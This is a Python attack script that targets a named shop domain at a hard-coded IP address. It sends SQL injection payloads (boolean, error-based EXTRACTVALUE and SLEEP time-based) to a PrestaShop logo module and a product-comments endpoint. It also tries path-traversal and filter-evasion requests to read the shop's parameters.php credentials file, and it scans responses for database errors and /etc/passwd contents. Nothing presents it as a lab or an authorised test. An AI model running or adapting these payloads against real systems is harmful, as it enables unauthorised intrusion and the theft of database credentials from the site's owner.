#!/usr/bin/env python3
import json, time, ssl, socket, re
from urllib.parse import quote
IP='57.128.124.17'; PROD='subsonic.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
ERR=re.compile(r'(SQLSTATE|You have an error|mysqli|SQL syntax|Fatal error|Uncaught|Doctrine|PDOException|Duplicate entry|doesn.t exist|XPATH syntax|Warning:|root:x:0)',re.I)
def http(meth,path,body=None,hdrs=None,timeout=25):
    t0=time.time(); data=body.encode() if isinstance(body,str) else (body or b'')
    h={'Host':PROD,'User-Agent':UA,'Accept':'application/json,text/html,*/*','Accept-Encoding':'identity','Connection':'close'}
    if body is not None:
        h['Content-Type']='application/x-www-form-urlencoded'; h['Content-Length']=str(len(data))
    for k,v in (hdrs or {}).items(): h[k]=v
    req=('%s %s HTTP/1.1\r\n'%(meth,path))+''.join('%s: %s\r\n'%(k,v) for k,v in h.items())+'\r\n'
    code=-1; loc=''; txt=''; err=''
    try:
        sock=socket.create_connection((IP,443),timeout=timeout)
        ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        ctx.set_alpn_protocols(['http/1.1'])
        s=ctx.wrap_socket(sock,server_hostname=PROD); s.sendall(req.encode()+data)
        buf=b''
        while True:
            ch=s.recv(65536)
            if not ch: break
            buf+=ch
            if len(buf)>3400000: break
        s.close()
        head,_,rest=buf.partition(b'\r\n\r\n'); lines=head.decode('latin-1').split('\r\n')
        mm=re.match(r'HTTP/\d\.\d (\d+)',lines[0] if lines else ''); code=int(mm.group(1)) if mm else -1
        hl='\n'.join(lines).lower()
        for ln in lines[1:]:
            if ln.lower().startswith('location:'): loc=ln.split(':',1)[1].strip()
        if 'transfer-encoding: chunked' in hl:
            out=b''; p=rest
            while True:
                i=p.find(b'\r\n')
                if i<0: break
                try: n=int(p[:i].split(b';')[0],16)
                except: break
                if n==0: break
                out+=p[i+2:i+2+n]; p=p[i+2+n+2:]
            rest=out
        txt=rest.decode('utf-8','replace')
    except Exception as e: err=str(e)[:80]
    return code,txt,time.time()-t0,loc,err

def rep(label,code,txt,el,loc='',err='',show=0):
    marks=sorted(set(x.group(0)[:26] for x in ERR.finditer(txt)))[:5]
    keys=re.findall(r'"([0-9]{2,6})":\s*"',txt)[:8]
    print(json.dumps({'L':label,'code':code,'len':len(txt),'sec':round(el,2),'loc':loc[:70],'keys':keys,'marks':marks,'err':err}))
    if show and txt: print('BODY[%s]=%s'%(label,txt[:show].replace('\n',' ')))

R='/index.php?fc=module&module=phcompatlogos&controller=render&ajax=1&ids='
# baseline + boolean + error + time based
cases=['890','890,891','890%20AND%201=1','890%20AND%201=2',
       "890%20AND%20(SELECT%201)=1","890%20AND%20(SELECT%201)=2",
       "890%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,version()))",
       "890%20AND%20(SELECT%20SLEEP(5))",
       "890)%20AND%20(SELECT%201)=1--%20-","890%27","890%27%20AND%20%271%27=%271","890%27%20AND%20%271%27=%272"]
for c in cases:
    code,txt,el,loc,err=http('GET',R+c,timeout=40)
    rep('ids:'+c[:40],code,txt,el,loc,err,show=160)
# alternate param names
for c in ['id=890','ids[]=890','ids[]=890%27','product_ids=890','id_product=890']:
    if '=' in c: p='/index.php?fc=module&module=phcompatlogos&controller=render&ajax=1&'+c
    code,txt,el,loc,err=http('GET',p); rep('alt:'+c,code,txt,el,loc,err,show=120)
# comment grade with proper payloads (it returned 0 bytes - try POST + ids)
for m,b in [('GET','/module/productcomments/CommentGrade?id_products=890'),
            ('GET','/module/productcomments/CommentGrade?id_products[]=890&id_products[]=891'),
            ('POST','/module/productcomments/CommentGrade'),]:
    hs={'Content-Type':'application/x-www-form-urlencoded'} if m=='POST' else {}
    code,txt,el,loc,err=http(m,b if m=='GET' else '/module/productcomments/CommentGrade',body='id_products[]=890' if m=='POST' else None)
    rep('pc:'+m+':'+b[:40],code,txt,el,loc,err,show=200)

# ---- LFI evasions on parameters.php / etc passwd
lfi=['/download-file.php?filename=../../app/config/parameters.php',
 '/download-file.php/../../app/config/parameters.php',
 '/DOWNLOAD-FILE.PHP?filename=../../app/config/parameters.php',
 '/download-file%2ephp?filename=../../app/config/parameters.php',
 '/download-file.php;.css?filename=../../app/config/parameters.php',
 '//download-file.php?filename=../../app/config/parameters.php',
 '/./download-file.php?filename=../../app/config/parameters.php',
 '/download-file.php/.css?filename=../../app/config/parameters.php',
 '/download-file.php?filename=..%252f..%252fapp%252fconfig%252fparameters.php',
 '/download-file.php?filename[]=../../app/config/parameters.php',
 '/download-file.php?filename=../../app/config/parameters.php%00.jpg',
 '/app/config/parameters.php%2f','/app/config/parameters.php;.css','/app/config/parameters.php.',
 '/app/config/./parameters.php','//app//config//parameters.php','/app/config/parameters.ph%70',
 '/var/cache/prod/appParameters.php','/var/cache/prod/appParameters.php;.css']
for p in lfi:
    code,txt,el,loc,err=http('GET',p)
    rep('lfi:'+p[:70],code,txt,el,loc,err,show=(300 if code not in (403,404) else 0))
print('=== END e ===')
